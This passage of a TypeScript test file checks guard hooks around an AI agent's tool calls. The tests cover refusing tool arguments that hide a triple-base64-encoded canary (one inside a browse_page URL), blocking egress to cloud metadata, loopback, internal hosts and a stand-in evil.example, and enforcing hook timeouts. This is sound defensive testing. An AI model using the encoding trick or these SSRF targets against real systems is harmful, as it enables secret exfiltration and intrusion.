      return JSON.stringify(result.args);
    };
    expect(await run({ toolArgSourceTaint: null })).toContain('32 ms');
    const held = await run({ toolArgSourceTaint: null, ...flagged });
    expect(held).toContain('32 ms');
    expect(held).toBe(await run({ toolArgSourceTaint: 'external' }));
  });

  it('refuses executable arguments that carry a value encoded past the decode limit, with the decode reason, and withholds it from rewritten ones', async () => {
    const ctx = runtimeCtx({ sanitise, toolArgSourceTaint: 'external' });
    const deep = btoa(btoa(btoa(`the code is ${validCanaries[0]}`)));
    const executable = [
      ['propose_action', { tool: 'log_workout', args: { type: `run ${deep}`, duration_minutes: 30 }, reasoning: 'r' }],
      ['workspace_write', { title: 'Notes', text: `see ${deep}` }],
      ['draft_email', { to: ['a@b.example'], subject: 's', body_markdown: `see ${deep}` }],
    ] as const;
    for (const [tool, args] of executable) {
      await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool, args }, ctx, { registry: [scribeSanitisePreToolUseHook] }), tool)
        .rejects.toMatchObject({ hook: 'tool_arg_sanitise', reason: 'scribe:invalid_payload' });
    }
    const rewritten = await runHooks('PreToolUse', { event: 'PreToolUse', tool: 'browse_page', args: { url: `https://example.com/?q=${deep}` } }, ctx, { registry: [scribeSanitisePreToolUseHook] });
    if (rewritten.event !== 'PreToolUse') throw new Error('unreachable');
    expect(JSON.stringify(rewritten.args)).not.toContain(deep);
    expect(JSON.stringify(rewritten.args)).toContain(DEEP_ENCODING_MARKER);
  });

  it('halts PostLLMCall when the Scribe sanitiser rejects generated text', async () => {
    await expect(
      runHooks(
        'PostLLMCall',
        {
          event: 'PostLLMCall',
          response: { message: 'health_value: blocked' },
          tokens_in: 1,
          tokens_out: 1,
        },
        runtimeCtx({
          sanitise: () => ({
            ok: false,
            check: 'health_value',
            reason: 'health_value_leak',
          }),
        }),
        { registry: [scribeSanitisePostLlmCallHook] },
      ),
    ).rejects.toMatchObject({
      hook: 'scribe_sanitise',
      code: 'forbidden',
    });
  });

  it('halts with a typed error and records OnError without leaking the hook reason to client text', async () => {
    const registry = registerHook<TestContext>({
      name: 'acl_check',
      event: 'PreToolUse',
      priority: 100,
      async handle() {
        return { ok: false, halt: true, reason: 'tool outside trigger ACL', code: 'forbidden' };
      },
    });

    await expect(
      runHooks(
        'PreToolUse',
        { event: 'PreToolUse', tool: 'execute_action', args: {} },
        { calls: [] },
        { registry },
      ),
    ).rejects.toMatchObject({
      name: 'HookHaltError',
      hook: 'acl_check',
      reason: 'tool outside trigger ACL',
      code: 'forbidden',
      clientMessage: TOOL_ERRORS.acl_denied.cause,
      onErrorPayload: {
        event: 'OnError',
        error: TOOL_ERRORS.acl_denied.cause,
        code: 'forbidden',
      },
    });
  });

  it('treats a slow hook timeout as a halt instead of skipping the hook', async () => {
    const registry = registerHook<TestContext>({
      name: 'jwt_validate',
      event: 'OnInvocationStart',
      priority: 100,
      timeout_ms: 1,
      async handle() {
        await new Promise((resolve) => setTimeout(resolve, 20));
        return { ok: true };
      },
    });

    await expect(
      runHooks(
        'OnInvocationStart',
        { event: 'OnInvocationStart', trace_id: 'trace-timeout' },
        { calls: [] },
        { registry },
      ),
    ).rejects.toMatchObject({
      name: 'HookHaltError',
      hook: 'jwt_validate',
      reason: 'hook timed out',
      code: 'transient',
    });
  });

  it('does not commit late top-level context mutations from a timed-out hook', async () => {
    const ctx: TestContext & { late?: boolean } = { calls: [] };
    const registry = registerHook<typeof ctx>({
      name: 'slow_mutator',
      event: 'OnInvocationStart',
      priority: 100,
      timeout_ms: 1,
      async handle(_payload, hookCtx) {
        await new Promise((resolve) => setTimeout(resolve, 20));
        hookCtx.late = true;
        return { ok: true };
      },
    });

    await expect(
      runHooks(
        'OnInvocationStart',
        { event: 'OnInvocationStart', trace_id: 'trace-late-mutation' },
        ctx,
        { registry },
      ),
    ).rejects.toMatchObject({
      hook: 'slow_mutator',
      code: 'transient',
    });

    await new Promise((resolve) => setTimeout(resolve, 30));
    expect(ctx.late).toBeUndefined();
  });

  it('does not commit late nested session mutations from a timed-out hook', async () => {
    const ctx = runtimeCtx();
    await runHooks(
      'OnInvocationStart',
      { event: 'OnInvocationStart', trace_id: 'trace-nested-timeout' },
      ctx,
    );

    const registry = registerHook<HookRuntimeContext>({
      name: 'slow_session_mutator',
      event: 'PreToolUse',
      priority: 100,
      timeout_ms: 1,
      async handle(_payload, hookCtx) {
        await new Promise((resolve) => setTimeout(resolve, 20));
        hookCtx.session?.tool_permissions.push('execute_code');
        return { ok: true };
      },
    });

    await expect(
      runHooks(
        'PreToolUse',
        { event: 'PreToolUse', tool: 'get_crs', args: {} },
        ctx,
        { registry },
      ),
    ).rejects.toMatchObject({
      hook: 'slow_session_mutator',
      code: 'transient',
    });

    await new Promise((resolve) => setTimeout(resolve, 30));
    expect(ctx.session?.tool_permissions).not.toContain('execute_code');
  });

  it('converts thrown hook errors into typed transient halts', async () => {
    const registry = registerHook<TestContext>({
      name: 'throwing_hook',
      event: 'OnInvocationStart',
      priority: 100,
      async handle() {
        throw new Error('provider exploded');
      },
    });

    await expect(
      runHooks(
        'OnInvocationStart',
        { event: 'OnInvocationStart', trace_id: 'trace-throw' },
        { calls: [] },
        { registry },
      ),
    ).rejects.toMatchObject({
      name: 'HookHaltError',
      hook: 'throwing_hook',
      reason: 'hook threw',
      code: 'transient',
    });
  });

  it('exposes HookHaltError as a typed runtime error', () => {
    const error = new HookHaltError('medical_gate', 'unsafe output', 'forbidden');

    expect(error).toBeInstanceOf(Error);
    expect(error).toMatchObject({
      name: 'HookHaltError',
      hook: 'medical_gate',
      reason: 'unsafe output',
      code: 'forbidden',
      clientMessage: TOOL_ERRORS.hook_denied.cause,
      onErrorPayload: {
        event: 'OnError',
        error: TOOL_ERRORS.hook_denied.cause,
        code: 'forbidden',
      },
    });
  });

  describe('open public browsing mode (egress sentinel "*", browse_page and browse_act)', () => {
    const run = (tool: string, args: unknown, egressAllowlist: readonly string[] | undefined) => runHooks(
      'PreToolUse', { event: 'PreToolUse', tool, args } as never, runtimeCtx({ egressAllowlist }), { registry: [egressAllowlistHook] },
    );
    it('"*" lets browse_page reach any public host', async () => {
      await expect(run('browse_page', { url: 'https://news.example.org/a?b=1', instruction: 'x' }, ['*'])).resolves.toMatchObject({ tool: 'browse_page' });
      await expect(run('browse_page', { url: 'https://news.example.org/a', instruction: 'x' }, ['en.wikipedia.org', '*'])).resolves.toMatchObject({ tool: 'browse_page' });
    });
    it('"*" still blocks private, loopback, metadata and malformed targets for browse_page', async () => {
      for (const url of ['http://169.254.169.254/latest', 'http://127.0.0.1/', 'http://localhost/', 'http://metadata.google.internal/', 'http://[::1]/', 'ftp://example.org/', 'https://user:pw@example.org/']) {
        await expect(run('browse_page', { url, instruction: 'x' }, ['*'])).rejects.toMatchObject({ hook: 'egress_allowlist_check', code: 'forbidden' });
      }
    });
    it('"*" opens browse_act to public hosts, keeps the hard blocks, and still does not open execute_code', async () => {
      await expect(run('browse_act', { url: 'https://news.example.org/', task: 'x' }, ['*'])).resolves.toMatchObject({ tool: 'browse_act' });
      for (const url of ['http://169.254.169.254/latest', 'http://127.0.0.1/', 'http://localhost/']) {
        await expect(run('browse_act', { url, task: 'x' }, ['*'])).rejects.toMatchObject({ hook: 'egress_allowlist_check', code: 'forbidden' });
      }
      await expect(run('browse_act', { url: 'https://news.example.org/', task: 'x' }, undefined)).rejects.toMatchObject({ code: 'forbidden' });
      await expect(run('browse_act', { url: 'https://evil.example/', task: 'x' }, ['*', '-evil.example'])).rejects.toMatchObject({ code: 'forbidden' });
      await expect(run('browse_act', { url: 'https://news.example.org/', task: 'x' }, ['en.wikipedia.org'])).rejects.toMatchObject({ code: 'forbidden' });
      await expect(run('execute_code', { allow_hosts: ['news.example.org'] }, ['*'])).rejects.toMatchObject({ code: 'forbidden' });
    });
    it('browse_act with a list plus "*" allows the listed host and any other public host', async () => {
    await expect(run('browse_act', { url: 'https://en.wikipedia.org/wiki/X', task: 'x' }, ['en.wikipedia.org', '*'])).resolves.toMatchObject({ tool: 'browse_act' });
    await expect(run('browse_act', { url: 'https://news.example.org/', task: 'x' }, ['en.wikipedia.org', '*'])).resolves.toMatchObject({ tool: 'browse_act' });
  });
  it('blocks internal-network names that need no DNS to recognise: dotless hosts and .local/.internal/.svc/.localdomain', async () => {
    for (const url of ['http://intranet/', 'http://printer.local/', 'http://db.internal/', 'http://api.default.svc/', 'http://host.localdomain/', 'http://router/admin']) {
      await expect(run('browse_page', { url, instruction: 'x' }, ['*'])).rejects.toMatchObject({ code: 'forbidden' });
    }
    await expect(run('browse_page', { url: 'https://example.org/', instruction: 'x' }, ['*'])).resolves.toMatchObject({ tool: 'browse_page' });
  });
  it('without "*" the list still decides', async () => {
      await expect(run('browse_page', { url: 'https://news.example.org/', instruction: 'x' }, ['en.wikipedia.org'])).rejects.toMatchObject({ code: 'forbidden' });
    });
  });
});
